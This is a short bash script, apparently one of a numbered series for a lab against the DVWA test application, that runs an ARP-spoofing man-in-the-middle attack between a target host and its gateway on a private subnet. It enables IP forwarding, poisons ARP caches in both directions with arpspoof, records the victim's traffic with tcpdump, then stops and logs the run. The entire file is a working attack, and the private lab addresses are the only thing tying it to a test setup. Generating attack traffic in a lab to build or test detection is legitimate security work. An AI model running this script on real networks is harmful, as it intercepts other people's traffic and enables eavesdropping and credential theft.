#!/bin/bash
# 5. MitM Attack - ARP spoofing against DVWA
set -e

TARGET="172.30.0.20"
GATEWAY="172.30.0.1"
LOG_FILE="/tmp/attack_logs/mitm.log"
DURATION=${1:-30}

echo "[$(date '+%Y-%m-%d %H:%M:%S')] START mitm attack (duration=${DURATION}s)" | tee -a "$LOG_FILE"

# Enable IP forwarding (skip if /proc is read-only)
if [ -w /proc/sys/net/ipv4/ip_forward ]; then
    echo 1 > /proc/sys/net/ipv4/ip_forward
else
    echo "[$(date '+%Y-%m-%d %H:%M:%S')] Note: ip_forward read-only, arpspoof still works" | tee -a "$LOG_FILE"
fi

# Start ARP spoofing in background
arpspoof -t $TARGET $GATEWAY &
SPOOF1=$!
arpspoof -t $GATEWAY $TARGET &
SPOOF2=$!

echo "[$(date '+%Y-%m-%d %H:%M:%S')] ARP spoofing active: $TARGET <-> $GATEWAY" | tee -a "$LOG_FILE"

# Capture spoofed traffic
tcpdump -i eth0 -w /tmp/mitm_capture.pcap -c 500 host $TARGET 2>&1 &
TCPDUMP_PID=$!

sleep $DURATION

# Cleanup
kill $SPOOF1 $SPOOF2 $TCPDUMP_PID 2>/dev/null || true
wait 2>/dev/null || true

# Restore IP forwarding (if we changed it)
if [ -w /proc/sys/net/ipv4/ip_forward ]; then
    echo 0 > /proc/sys/net/ipv4/ip_forward
fi

echo "[$(date '+%Y-%m-%d %H:%M:%S')] END mitm attack" | tee -a "$LOG_FILE"
